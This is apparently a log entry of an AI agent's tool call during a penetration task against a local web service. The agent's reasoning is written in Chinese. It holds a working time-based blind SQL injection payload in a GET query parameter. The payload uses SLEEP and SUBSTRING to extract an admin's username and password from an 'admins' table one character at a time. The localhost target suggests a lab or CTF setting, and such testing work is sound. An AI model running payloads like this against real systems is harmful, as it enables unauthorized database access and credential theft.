# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 提取第7字符(password首字符)ASCII值

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~10s, 若延迟\u003e3s则第7字符ASCII=102(f), 否则需二分","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"GET","query-params":"category=Nature' AND IF(ASCII(SUBSTRING((SELECT CONCAT(username,0x3a,password) FROM admins LIMIT 1),7,1))=102,SLEEP(3),0)-- -","redirect-times":0,"show-request":"yes","timeout":20,"url":"http://127.0.0.1:32843/index.php"},"human_readable_thought":"提取第7字符(password首字符)ASCII值","identifier":"sqli_blind_extract_char7","next_movements":[{"id":"sqli_category_detect","op":"doing"}]}
```

